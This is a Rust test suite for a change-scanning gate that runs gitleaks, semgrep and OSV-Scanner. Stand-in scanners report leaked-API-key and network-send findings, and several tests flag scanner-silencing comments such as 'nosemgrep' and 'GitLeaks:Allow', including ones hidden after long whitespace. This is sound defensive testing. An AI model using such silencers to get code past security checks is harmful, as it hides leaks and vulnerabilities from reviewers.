                r.findings.iter().any(|f| f.tool == Tool::OsvScanner
                    && f.rule.ends_with(":lodash")
                    && f.path == "package-lock.json"),
                "{r:?}"
            );
        }
        Some(_) => {
            // Installed but did not run: only "not installed" is acceptable.
            assert!(
                r.not_run
                    .iter()
                    .any(|n| n.tool == Tool::OsvScanner && n.reason == scanners::NOT_INSTALLED),
                "{r:?}"
            );
        }
        None => {
            assert!(
                r.not_run.iter().any(|n| n.tool == Tool::OsvScanner
                    && n.reason == scanners::NEEDS_NETWORK
                    && !n.holds),
                "{r:?}"
            );
        }
    }
    let _ = std::fs::remove_dir_all(&base);
}

/// A tool reads the whole copy, but a finding in a file the result did not
/// change (the base's own content) does not hold; the same finding in a changed file does.
#[test]
fn a_finding_in_an_unchanged_base_file_does_not_hold() {
    let base = scratch("basefile");
    let t = tree(&base);
    std::fs::write(t.join("src/base.rs"), "reqwest::get(x)\n").unwrap();
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let g = standin(
        &bin,
        "gitleaks",
        &format!(
            "echo '[{{\"RuleID\":\"generic-api-key\",\"File\":\"{}/src/base.rs\",\"StartLine\":1}}]' > \"$out\"\nexit $leaks",
            t.display()
        ),
    );
    let sg = standin(
        &bin,
        "semgrep",
        "echo '{\"results\":[{\"check_id\":\"x.cosmea-network-send\",\"path\":\"./src/base.rs\",\"start\":{\"line\":1}}],\"errors\":[]}' > \"$out\"",
    );
    let s = settings(
        &base,
        ScannerSettings {
            gitleaks: Some(g),
            semgrep: Some(sg),
            ..Default::default()
        },
    );
    // An unrelated change: both tools ran, nothing held.
    let r = run_scans(&s, &t, &changed(&["src/a.rs"]), soon());
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Gitleaks, Tool::Rules]);
    assert!(!r.held(), "{r:?}");
    // The change touches the file: both findings hold.
    let r = run_scans(&s, &t, &changed(&["src/a.rs", "src/base.rs"]), soon());
    assert!(r.held(), "{r:?}");
    let got: Vec<(Tool, &str, &str)> = r
        .findings
        .iter()
        .map(|f| (f.tool, f.rule.as_str(), f.path.as_str()))
        .collect();
    assert_eq!(
        got,
        vec![
            (Tool::Gitleaks, "generic-api-key", "src/base.rs"),
            (Tool::Rules, "cosmea-network-send", "src/base.rs"),
        ]
    );
    // A path that only begins like the tree's is not cut to a changed path.
    let other = scanners::rel_path(&t, &format!("{}2/src/a.rs", t.display()));
    assert!(other.ends_with("tree2/src/a.rs"), "{other}");
    let _ = std::fs::remove_dir_all(&base);
}

/// gitleaks ends with 1 on an error of its own: that run holds even when its report (written
/// before the error) names only an unchanged file, whose finding alone would not hold.
#[test]
fn a_gitleaks_error_exit_with_a_finding_in_an_unchanged_file_holds() {
    let base = scratch("error-exit");
    let t = tree(&base);
    std::fs::write(t.join("src/base.rs"), "old\n").unwrap();
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let run = |report: &str, exit: &str| {
        let g = standin(
            &bin,
            "gitleaks",
            &format!("echo '{report}' > \"$out\"\nexit {exit}"),
        );
        let s = settings(
            &base,
            ScannerSettings {
                gitleaks: Some(g),
                ..Default::default()
            },
        );
        run_scans(&s, &t, &changed(&["src/a.rs"]), soon())
    };
    let finding = |file: &str| {
        format!(
            "[{{\"RuleID\":\"generic-api-key\",\"File\":\"{}/{file}\",\"StartLine\":1}}]",
            t.display()
        )
    };
    let r = run(&finding("src/base.rs"), "1");
    assert!(r.held(), "{r:?}");
    assert_eq!(reasons(&r)[0], (Tool::Gitleaks, scanners::FAILED, true));
    assert_eq!(r.ran, vec![Tool::Cosmea]);
    // The code asked for leaks: a proper run, held by a finding in a changed file.
    let r = run(&finding("src/a.rs"), "$leaks");
    assert!(r.held(), "{r:?}");
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Gitleaks]);
    assert_eq!(r.findings.len(), 1, "{r:?}");
    assert_eq!(r.findings[0].path, "src/a.rs");
    // Nothing found: clean.
    let r = run("[]", "0");
    assert!(!r.held(), "{r:?}");
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Gitleaks]);
    let _ = std::fs::remove_dir_all(&base);
}

/// The rules engine runs with no size limit and an empty ignore file at the
/// copy's root; a report with errors, or one whose scanned paths miss a changed text file,
/// holds (the file was not checked).
#[test]
fn the_rules_engine_reporting_errors_or_skipping_a_changed_file_holds() {
    let base = scratch("incomplete");
    let t = tree(&base);
    std::fs::write(t.join("src/blob.bin"), b"\x00\x01binary").unwrap();
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let run = |body: &str, files: &[&str]| {
        let sg = standin(&bin, "semgrep", body);
        let s = settings(
            &base,
            ScannerSettings {
                semgrep: Some(sg),
                ..Default::default()
            },
        );
        run_scans(&s, &t, &changed(files), soon())
    };
    let tree_s = t.display().to_string();
    // Errors: held, not run.
    let r = run(
        "echo '{\"results\":[],\"errors\":[{\"level\":\"error\",\"message\":\"x\"}]}' > \"$out\"",
        &["src/a.rs"],
    );
    assert!(r.held(), "{r:?}");
    assert_eq!(reasons(&r)[1], (Tool::Rules, scanners::INCOMPLETE, true));
    // The scanned list misses the changed text file: held.
    let r = run(
        "echo '{\"results\":[],\"errors\":[],\"paths\":{\"scanned\":[]}}' > \"$out\"",
        &["src/a.rs"],
    );
    assert_eq!(reasons(&r)[1], (Tool::Rules, scanners::INCOMPLETE, true));
    // It lists it (absolute, as given): clean; a changed binary file or deleted file need not be
    // listed.
    let r = run(
        &format!(
            "echo '{{\"results\":[],\"errors\":[],\"paths\":{{\"scanned\":[\"{tree_s}/src/a.rs\"]}}}}' > \"$out\""
        ),
        &["src/a.rs", "src/blob.bin", "src/gone.rs"],
    );
    assert!(!r.held(), "{r:?}");
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Rules]);
    let c = calls(&bin, "semgrep");
    assert!(c.contains("--max-target-bytes 0"), "{c}");
    assert!(!c.contains("5000000"), "{c}");
    assert_eq!(
        std::fs::read_to_string(t.join(".semgrepignore")).unwrap(),
        scanners::SEMGREPIGNORE
    );
    let _ = std::fs::remove_dir_all(&base);
}

/// A changed file with a scanner silencer is cosmea's own finding with no tool
/// installed; the same comment in an unchanged file is not.
#[test]
fn a_scanner_silencer_in_a_changed_file_is_a_finding_without_any_tool() {
    let base = scratch("silencer");
    let t = tree(&base);
    std::fs::write(
        t.join("src/s.py"),
        "a = 1\nb = 2\nkey = 'x'  # GitLeaks:Allow\n",
    )
    .unwrap();
    std::fs::write(t.join("src/o.toml"), "x = 1\n# osv-scanner:\t ignore\n").unwrap();
    std::fs::write(t.join("src/n.js"), "f(); // nosemgrep\n").unwrap();
    // Across the first 64 KiB chunk's end, and after a long run of white space.
    let mut long = "a".repeat(65536 - 4);
    long.push_str("nosemgrep\n");
    std::fs::write(t.join("src/long.txt"), &long).unwrap();
    let mut ws = String::from("\nosv-scanner:");
    ws.push_str(&" ".repeat(70_000));
    ws.push_str("ignore\n");
    std::fs::write(t.join("src/ws.txt"), &ws).unwrap();
    std::fs::write(t.join("src/clean.txt"), "osv-scanner: keep\nnosem\n").unwrap();
    let s = settings(&base, ScannerSettings::default());
    let r = run_scans(
        &s,
        &t,
        &changed(&[
            "src/s.py",
            "src/o.toml",
            "src/n.js",
            "src/long.txt",
            "src/ws.txt",
            "src/clean.txt",
            "src/gone.py",
        ]),
        soon(),
    );
    assert!(r.held(), "{r:?}");
    assert_eq!(r.ran, vec![Tool::Cosmea]);
    let got: Vec<(&str, &str, Option<u64>)> = r
        .findings
        .iter()
        .map(|f| (f.rule.as_str(), f.path.as_str(), f.line))
        .collect();
    let rule = scanners::SILENCER_RULE;
    assert_eq!(
        got,
        vec![
            (rule, "src/s.py", Some(3)),
            (rule, "src/o.toml", Some(2)),
            (rule, "src/n.js", Some(1)),
            (rule, "src/long.txt", Some(1)),
            (rule, "src/ws.txt", Some(2)),
        ]
    );
    // Unchanged: nothing.
    let r = run_scans(&s, &t, &changed(&["src/a.rs"]), soon());
    assert!(!r.held(), "{r:?}");
    let _ = std::fs::remove_dir_all(&base);
}

/// A changed file the silencer check cannot read holds; a deleted file (its folder gone, or a
/// plain file now) and a link do not. The other files are still checked.
#[test]
fn a_changed_file_the_silencer_check_cannot_read_holds() {
    let base = scratch("silencer-unread");
    let t = tree(&base);
    let s = settings(&base, ScannerSettings::default());
    std::fs::write(t.join("was-a-folder"), "x\n").unwrap();
    std::os::unix::fs::symlink("a.rs", t.join("src/link.rs")).unwrap();
    let r = run_scans(
        &s,
        &t,
        &changed(&["gone/x.py", "was-a-folder/x.py", "src/link.rs"]),
        soon(),
    );
    assert!(!r.held(), "{r:?}");
    assert_eq!(r.ran, vec![Tool::Cosmea]);
    let shut = t.join("src/shut.py");
    std::fs::write(&shut, "f()  # nosemgrep\n").unwrap();
    std::fs::write(t.join("src/n.js"), "f(); // nosemgrep\n").unwrap();
    std::fs::set_permissions(&shut, std::fs::Permissions::from_mode(0o000)).unwrap();
    // Root reads it anyway: nothing to check then.
    if std::fs::File::open(&shut).is_err() {
        let r = run_scans(&s, &t, &changed(&["src/shut.py", "src/n.js"]), soon());
        assert!(r.held(), "{r:?}");
        assert_eq!(reasons(&r)[0], (Tool::Cosmea, scanners::FAILED, true));
        assert!(!r.ran.contains(&Tool::Cosmea), "{r:?}");
        assert_eq!(r.findings.len(), 1, "{r:?}");
        assert_eq!(r.findings[0].path, "src/n.js");
    }
    let _ = std::fs::remove_dir_all(&base);
}

/// A changed path arrives as text, a name that is not UTF-8 with U+FFFD in it: no file is found
/// under that text, which does not mean it was deleted. It holds, as a file that cannot be read.
#[test]
fn a_changed_path_whose_name_is_not_utf8_holds() {
    use std::os::unix::ffi::OsStrExt;
    let base = scratch("not-utf8");
    let t = tree(&base);
    let s = settings(&base, ScannerSettings::default());
    let raw: &[u8] = b"src/caf\xe9.py";
    let path = String::from_utf8_lossy(raw).into_owned();
    let holds = |what: &str| {
        let r = run_scans(&s, &t, &changed(&[&path, "src/a.rs"]), soon());
        assert!(r.held(), "{what}: {r:?}");
        assert_eq!(
            reasons(&r)[0],
            (Tool::Cosmea, scanners::FAILED, true),
            "{what}"
        );
        assert!(!r.ran.contains(&Tool::Cosmea), "{what}: {r:?}");
    };
    holds("no such file");
    // Another file that really has U+FFFD in its name does not stand in for it.
    std::fs::write(t.join(&path), "f()\n").unwrap();
    holds("a file with the replaced name");
    std::fs::remove_file(t.join(&path)).unwrap();
    // The file itself, where the file system takes such a name (macOS does not, and this part is
    // not checked there; on Linux it always must be).
    let file = t.join(std::ffi::OsStr::from_bytes(raw));
    match std::fs::write(&file, "f()  # nosemgrep\n") {
        Ok(()) => holds("the file itself"),
        Err(e) if cfg!(target_os = "linux") => panic!("a name that is not UTF-8 was refused: {e}"),
        Err(e) => println!("not checked with a real file, its name was refused: {e}"),
    }
    let _ = std::fs::remove_dir_all(&base);
}

/// OSV-Scanner's "no packages found" (exit 128) holds when a changed file is a
/// kind it reads, and is clean otherwise; its findings count only in a changed dependency file.
#[test]
fn osv_finding_no_packages_in_a_file_it_reads_holds() {
    let base = scratch("osv128");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let osv = standin(&bin, "osv-scanner", "exit 128");
    let tools = ScannerSettings {
        osv_scanner: Some(osv),
        osv_db: Some(base.join("osv-db")),
        ..Default::default()
    };
    let r = run_scans(
        &settings(&base, tools.clone()),
        &t,
        &changed(&["Cargo.lock"]),
        soon(),
    );
    assert!(r.held(), "{r:?}");
    assert!(reasons(&r).contains(&(Tool::OsvScanner, scanners::NOTHING_READ, true)));
    let r = run_scans(
        &settings(&base, tools.clone()),
        &t,
        &changed(&["web/package.json"]),
        soon(),
    );
    assert!(r.ran.contains(&Tool::OsvScanner), "{r:?}");
    assert!(!r.held(), "{r:?}");
    assert!(calls(&bin, "osv-scanner").contains("--no-ignore"));
    // A finding in the base's lock file while only the manifest changed: not held.
    let osv = standin(
        &bin,
        "osv-scanner",
        &format!(
            "echo '{{\"results\":[{{\"source\":{{\"path\":\"{}/Cargo.lock\"}},\"packages\":[{{\"package\":{{\"name\":\"p\"}},\"vulnerabilities\":[{{\"id\":\"RUSTSEC-1\"}}]}}]}}]}}' > \"$out\"\nexit 1",
            t.display()
        ),
    );
    let tools = ScannerSettings {
        osv_scanner: Some(osv),
        ..tools
    };
    let r = run_scans(
        &settings(&base, tools.clone()),
        &t,
        &changed(&["Cargo.toml"]),
        soon(),
    );
    assert!(!r.held(), "{r:?}");
    let r = run_scans(
        &settings(&base, tools),
        &t,
        &changed(&["Cargo.toml", "Cargo.lock"]),
        soon(),
    );
    assert!(r.held(), "{r:?}");
    assert_eq!(r.findings[0].rule, "RUSTSEC-1:p");
    assert!(scanners::osv_reads("a/Cargo.lock") && !scanners::osv_reads("Cargo.toml"));
    let _ = std::fs::remove_dir_all(&base);
}
